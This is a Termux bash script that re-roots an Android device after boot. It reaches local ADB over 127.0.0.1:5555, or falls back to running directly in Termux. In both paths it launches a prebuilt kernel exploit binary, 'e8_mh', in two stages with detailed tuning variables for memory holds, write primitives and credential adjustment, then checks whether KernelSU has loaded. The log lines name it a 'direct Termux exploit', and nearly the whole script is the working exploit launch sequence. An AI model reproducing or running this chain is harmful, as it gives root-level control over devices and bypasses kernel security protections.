#!/data/data/com.termux/files/usr/bin/bash
export PREFIX=/data/data/com.termux/files/usr
export HOME=/data/data/com.termux/files/home
export PATH="$PREFIX/bin:$PATH"
export TMPDIR="$PREFIX/tmp"
export LD_LIBRARY_PATH="$PREFIX/lib"
LOG="$HOME/reroot.log"
mkdir -p "$TMPDIR"
log() { printf '%s %s\n' "$(date '+%m-%d %H:%M:%S')" "$*" >> "$LOG"; }
LOCK="$HOME/.reroot.lock"
if ! mkdir "$LOCK" 2>/dev/null; then
  if [ -f "$LOCK/pid" ] && kill -0 "$(cat "$LOCK/pid")" 2>/dev/null; then
    echo "另一个重获 root 任务正在运行，跳过"
    exit 0
  fi
  rm -rf "$LOCK"
  mkdir "$LOCK" 2>/dev/null || exit 0
fi
echo $$ > "$LOCK/pid"
trap 'rm -rf "$LOCK" 2>/dev/null' EXIT INT TERM
printf '==== %s start\n' "$(date '+%F %T')" >> "$LOG"
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
  log "kernelsu already loaded"
  echo "KernelSU 已加载，无需重跑"
  exit 0
fi

# 1) Local ADB stays online at boot via persist.sys.usb.config=mass_storage,adb + allow_charging_adb=1.
ADB="$PREFIX/bin/adb"
"$ADB" start-server >/dev/null 2>&1
ok=0
for i in $(seq 1 45); do
  "$ADB" connect 127.0.0.1:5555 >>"$LOG" 2>&1
  if [ "$("$ADB" -s 127.0.0.1:5555 shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')" = "1" ]; then ok=1; break; fi
  sleep 2
done
if [ "$ok" = "1" ]; then
  log "adb tcp ready"
  if "$ADB" -s 127.0.0.1:5555 shell 'grep -q "^kernelsu " /proc/modules 2>/dev/null' >/dev/null 2>&1; then
    log "kernelsu already loaded (adb)"
    exit 0
  fi
  log "stage1 W1/W1b start (adb)"
  "$ADB" -s 127.0.0.1:5555 shell 'rm -f /data/local/tmp/ksu_fne/chain_status /data/local/tmp/ksu_fne/chain.log' >>"$LOG" 2>&1
  "$ADB" -s 127.0.0.1:5555 shell 'cd /data/local/tmp/rmo217 && exec env \
   GL_AIM_DM=1 GL_W1_ATTEMPTS=1 GL_ROUTE_ATTEMPTS=1 \
   GL_HOLD_CHAIN=1 GL_HOLD_WAITER=1 GL_PUNCH_IN_WINDOW=1 GL_PUNCH_DELAY_USEC=0 \
   GL_MCAST_ROUTE=1 GL_PROBE_BOOTID=0 GL_SPRAY_TEST=0 GL_STAMP_SYNC=0 \
   GL_MEMSTART_PROBE_SEC=8 GL_STAMP_ECHO=1 \
   GL_MMAP_HOLD=1 GL_MMAP_HOLD_DELAY_US=4000 MCAST_SHIFT=22 \
   ./e8_mh --write1' >>"$LOG" 2>&1
  log "stage1 rc=$?"
  en="$("$ADB" -s 127.0.0.1:5555 shell getenforce 2>/dev/null | tr -d '\r')"
  sv="$("$ADB" -s 127.0.0.1:5555 shell cat /sys/module/module/parameters/sig_enforce 2>/dev/null | tr -d '\r')"
  log "stage1 state enforce=$en sig_enforce=$sv"
  sleep 1
  log "stage2 W2/chain start (adb)"
  "$ADB" -s 127.0.0.1:5555 shell 'cd /data/local/tmp/rmo217 && exec env \
   GL_MMAP_HOLD=1 GL_MMAP_HOLD_DELAY_US=4000 MCAST_SHIFT=22 GL_STAMP_SYNC=0 \
   GL_W2_ROUNDS=3 GL_W2_CRED_ADJ=0 GL_AIM_DM=1 GL_W1_ATTEMPTS=1 GL_ROUTE_ATTEMPTS=1 \
   GL_HOLD_CHAIN=1 GL_HOLD_WAITER=1 GL_PUNCH_IN_WINDOW=1 GL_PUNCH_DELAY_USEC=0 \
   GL_MCAST_ROUTE=1 GL_PROBE_BOOTID=0 GL_SPRAY_TEST=0 GL_MEMSTART_PROBE_SEC=8 \
   ./e8_mh' >>"$LOG" 2>&1
  log "stage2 rc=$?"
else
  log "adb tcp not ready; trying direct Termux exploit"
  D="$HOME/rmo217"
  if [ -x "$D/e8_mh" ]; then
    export GL_RUNTIME_DIR="$D"
    cd "$D" || exit 1
    log "direct stage1 W1/W1b start"
    env GL_RUNTIME_DIR="$D" \
      GL_AIM_DM=1 GL_W1_ATTEMPTS=1 GL_ROUTE_ATTEMPTS=1 \
      GL_HOLD_CHAIN=1 GL_HOLD_WAITER=1 GL_PUNCH_IN_WINDOW=1 GL_PUNCH_DELAY_USEC=0 \
      GL_MCAST_ROUTE=1 GL_PROBE_BOOTID=0 GL_SPRAY_TEST=0 GL_STAMP_SYNC=0 \
      GL_MEMSTART_PROBE_SEC=8 GL_STAMP_ECHO=1 \
      GL_MMAP_HOLD=1 GL_MMAP_HOLD_DELAY_US=4000 MCAST_SHIFT=22 \
      ./e8_mh --write1 >>"$LOG" 2>&1
    log "direct stage1 rc=$?"
    sleep 1
    log "direct stage2 W2/chain start"
    env GL_RUNTIME_DIR="$D" \
      GL_MMAP_HOLD=1 GL_MMAP_HOLD_DELAY_US=4000 MCAST_SHIFT=22 GL_STAMP_SYNC=0 \
      GL_W2_ROUNDS=3 GL_W2_CRED_ADJ=0 GL_AIM_DM=1 GL_W1_ATTEMPTS=1 GL_ROUTE_ATTEMPTS=1 \
      GL_HOLD_CHAIN=1 GL_HOLD_WAITER=1 GL_PUNCH_IN_WINDOW=1 GL_PUNCH_DELAY_USEC=0 \
      GL_MCAST_ROUTE=1 GL_PROBE_BOOTID=0 GL_SPRAY_TEST=0 GL_MEMSTART_PROBE_SEC=8 \
      ./e8_mh >>"$LOG" 2>&1
    log "direct stage2 rc=$?"
  else
    log "direct exploit binary missing at $D/e8_mh"
  fi
fi

for i in $(seq 1 60); do
  if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    log "success: kernelsu loaded"
    echo "KernelSU 临时 root 已就绪，请打开 KernelSU 管理器授权应用"
    exit 0
  fi
  sleep 2
done
log "all attempts failed"
echo "重获 root 失败，请查看 $LOG"
exit 1
